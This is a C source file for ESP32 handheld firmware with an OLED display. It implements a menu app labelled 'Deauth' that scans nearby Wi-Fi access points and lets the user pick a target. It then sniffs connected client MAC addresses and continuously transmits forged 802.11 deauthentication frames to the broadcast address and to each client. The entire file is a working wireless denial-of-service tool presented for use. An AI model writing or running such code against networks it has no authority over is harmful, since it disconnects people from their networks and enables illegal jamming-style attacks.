#include "app.h"
#include "ap_list.h"
#include "wifi_common.h"
#include "wifi_raw.h"
#include "config.h"
#include "display/ssd1306.h"
#include "ui/ui.h"
#include "esp_wifi.h"
#include "esp_timer.h"
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include "freertos/portmacro.h"
#include "esp_log.h"
#include <stdio.h>
#include <string.h>

#define DEAUTH_MAX_CLIENTS 12

static const char *TAG = "app_deauth";

static const uint16_t s_skull[16] = {
    0x07E0, 0x1FF8, 0x3FFC, 0x7FFE, 0x7FFE, 0x67E6, 0x67E6, 0x7FFE,
    0x7E7E, 0x3FFC, 0x3FFC, 0x1FF8, 0x0FF0, 0x07E0, 0x03C0, 0x0000,
};

typedef enum {
    VIEW_SCAN,
    VIEW_ATTACK,
} deauth_view_t;

static wifi_ap_record_t s_aps[AP_LIST_MAX];
static int s_ap_count;
static int s_top;
static int s_sel;
static deauth_view_t s_view;

static uint8_t s_bssid[6];
static uint8_t s_channel;
static char s_ssid[33];

static volatile bool s_run;
static volatile bool s_paused;
static volatile uint32_t s_frames;
static volatile uint32_t s_errors;
static volatile int s_client_count;
static uint8_t s_clients[DEAUTH_MAX_CLIENTS][6];
static TaskHandle_t s_task;
static portMUX_TYPE s_mux = portMUX_INITIALIZER_UNLOCKED;
static int64_t s_last_draw_ms;
static int s_phase;

static void add_client(const uint8_t *mac)
{
    if (mac[0] & 0x01) {
        return;
    }
    if (memcmp(mac, s_bssid, 6) == 0) {
        return;
    }
    portENTER_CRITICAL(&s_mux);
    for (int i = 0; i < s_client_count; i++) {
        if (memcmp(s_clients[i], mac, 6) == 0) {
            portEXIT_CRITICAL(&s_mux);
            return;
        }
    }
    if (s_client_count < DEAUTH_MAX_CLIENTS) {
        memcpy(s_clients[s_client_count], mac, 6);
        s_client_count++;
    }
    portEXIT_CRITICAL(&s_mux);
}

static void rx_cb(void *buf, wifi_promiscuous_pkt_type_t type)
{
    (void)type;
    const wifi_promiscuous_pkt_t *pkt = (const wifi_promiscuous_pkt_t *)buf;
    if (!pkt || pkt->rx_ctrl.sig_len < 24) {
        return;
    }
    if (pkt->rx_ctrl.channel != s_channel) {
        return;
    }
    const uint8_t *f = pkt->payload;
    const uint8_t *a1 = f + 4;
    const uint8_t *a2 = f + 10;

    if (memcmp(a1, s_bssid, 6) == 0) {
        add_client(a2);
    } else if (memcmp(a2, s_bssid, 6) == 0) {
        add_client(a1);
    }
}

static void deauth_task(void *arg)
{
    (void)arg;
    uint8_t frame[26];
    uint32_t seq = 0;

    while (s_run) {
        if (s_paused) {
            vTaskDelay(pdMS_TO_TICKS(5));
            continue;
        }

        wraw_build_deauth(frame, s_bssid, NULL, s_bssid);
        wraw_set_seq(frame, (uint16_t)seq++);
        if (wraw_send(frame, sizeof(frame)) != ESP_OK) {
            s_errors++;
        }
        s_frames++;

        uint8_t clients[DEAUTH_MAX_CLIENTS][6];
        int n;
        portENTER_CRITICAL(&s_mux);
        n = s_client_count;
        memcpy(clients, s_clients, (size_t)n * 6);
        portEXIT_CRITICAL(&s_mux);

        for (int i = 0; i < n; i++) {
            wraw_build_deauth(frame, s_bssid, clients[i], s_bssid);
            wraw_set_seq(frame, (uint16_t)seq++);
            if (wraw_send(frame, sizeof(frame)) != ESP_OK) {
                s_errors++;
            }
            s_frames++;

            wraw_build_deauth(frame, s_bssid, s_bssid, clients[i]);
            wraw_set_seq(frame, (uint16_t)seq++);
            if (wraw_send(frame, sizeof(frame)) != ESP_OK) {
                s_errors++;
            }
            s_frames++;
        }

        vTaskDelay(pdMS_TO_TICKS(2));
    }

    s_task = NULL;
    vTaskDelete(NULL);
}

static void draw_attack(void)
{
    char line[48];
    uint32_t frames = s_frames;
    uint32_t errors = s_errors;
    int clients = s_client_count;

    ssd1306_clear();
    ui_header("DEAUTH ATTACK");

    ui_draw_bitmap16(4, 20, s_skull, false);
    if ((s_phase % 12) < 2) {
        ssd1306_fill_rect(7, 25, 2, 2, true);
        ssd1306_fill_rect(15, 25, 2, 2, true);
    }
    for (int k = 0; k < 3; k++) {
        int r = 9 + ((s_phase + k * 4) % 11);
        ui_arc(12, 28, r, -52, 52);
    }

    snprintf(line, sizeof(line), "CH:%2d", s_channel);
    ui_text(34, 12, line);
    snprintf(line, sizeof(line), "TX:%lu", (unsigned long)frames);
    ui_text(34, 20, line);
    snprintf(line, sizeof(line), "Cli:%d", clients);
    ui_text(34, 28, line);
    snprintf(line, sizeof(line), "Err:%lu", (unsigned long)errors);
    ui_text(34, 36, line);
    snprintf(line, sizeof(line), "%.15s", s_ssid);
    ui_text(34, 44, line);

    if (s_paused && ((s_phase % 2) == 0)) {
        ssd1306_fill_rect(22, 27, 84, 11, true);
        ui_text_inv(28, 29, 72, "PAUSED");
    }

    ui_footer("OK:pause hold:back");
    ssd1306_flush();
}

static void start_attack(void)
{
    memcpy(s_bssid, s_aps[s_sel].bssid, 6);
    s_channel = s_aps[s_sel].primary;
    memcpy(s_ssid, s_aps[s_sel].ssid, 32);
    s_ssid[32] = '\0';

    s_frames = 0;
    s_errors = 0;
    s_client_count = 0;
    s_paused = false;
    memset(s_clients, 0, sizeof(s_clients));

    esp_err_t err = wifi_switch_mode(WIFI_MODE_AP);
    if (err != ESP_OK) {
        ESP_LOGE(TAG, "mode switch failed: %s", esp_err_to_name(err));
    }
    wifi_ap_configure("bruce", s_channel, true);
    wifi_set_channel(s_channel);

    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(rx_cb);
    esp_wifi_set_promiscuous(true);

    s_run = true;
    if (xTaskCreate(deauth_task, "deauth", 3072, NULL, 6, &s_task) != pdPASS) {
        ESP_LOGE(TAG, "task create failed");
        s_run = false;
    }

    s_view = VIEW_ATTACK;
    s_phase = 0;
    s_last_draw_ms = 0;
    draw_attack();
}

static void stop_attack(void)
{
    s_run = false;
    for (int i = 0; i < 40 && s_task; i++) {
        vTaskDelay(pdMS_TO_TICKS(5));
    }
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(NULL);
    wifi_switch_mode(WIFI_MODE_STA);
}

static void on_enter(void)
{
    s_view = VIEW_SCAN;
    s_top = 0;
    s_sel = 0;
    s_run = false;
    s_paused = false;
    s_task = NULL;

    ssd1306_clear();
    ui_header("Deauth");
    ui_center(28, "Scanning...");
    ssd1306_flush();

    wifi_switch_mode(WIFI_MODE_STA);
    s_ap_count = ap_list_scan(s_aps, AP_LIST_MAX);
    buttons_flush();
    ap_list_draw("Deauth: pick AP", s_aps, s_ap_count, s_top, s_sel);
}

static void on_leave(void)
{
    if (s_view == VIEW_ATTACK) {
        stop_attack();
    }
    s_view = VIEW_SCAN;
}

static void on_event(btn_event_t evt)
{
    if (s_view == VIEW_SCAN) {
        if (s_ap_count <= 0) {
            return;
        }
        if (evt == BTN_EVT_UP) {
            s_sel = (s_sel - 1 + s_ap_count) % s_ap_count;
        } else if (evt == BTN_EVT_DOWN) {
            s_sel = (s_sel + 1) % s_ap_count;
        } else if (evt == BTN_EVT_SELECT) {
            start_attack();
            return;
        } else {
            return;
        }
        if (s_sel < s_top) {
            s_top = s_sel;
        } else if (s_sel >= s_top + AP_LIST_ROWS) {
            s_top = s_sel - AP_LIST_ROWS + 1;
        }
        ap_list_draw("Deauth: pick AP", s_aps, s_ap_count, s_top, s_sel);
    } else {
        if (evt == BTN_EVT_SELECT) {
            s_paused = !s_paused;
            draw_attack();
        }
    }
}

static void on_tick(void)
{
    if (s_view != VIEW_ATTACK) {
        return;
    }
    int64_t now_ms = esp_timer_get_time() / 1000;
    if (now_ms - s_last_draw_ms >= 100) {
        s_last_draw_ms = now_ms;
        s_phase++;
        draw_attack();
    }
}

const app_t app_deauth = {
    .name = "Deauth",
    .enter = on_enter,
    .leave = on_leave,
    .event = on_event,
    .tick = on_tick,
};
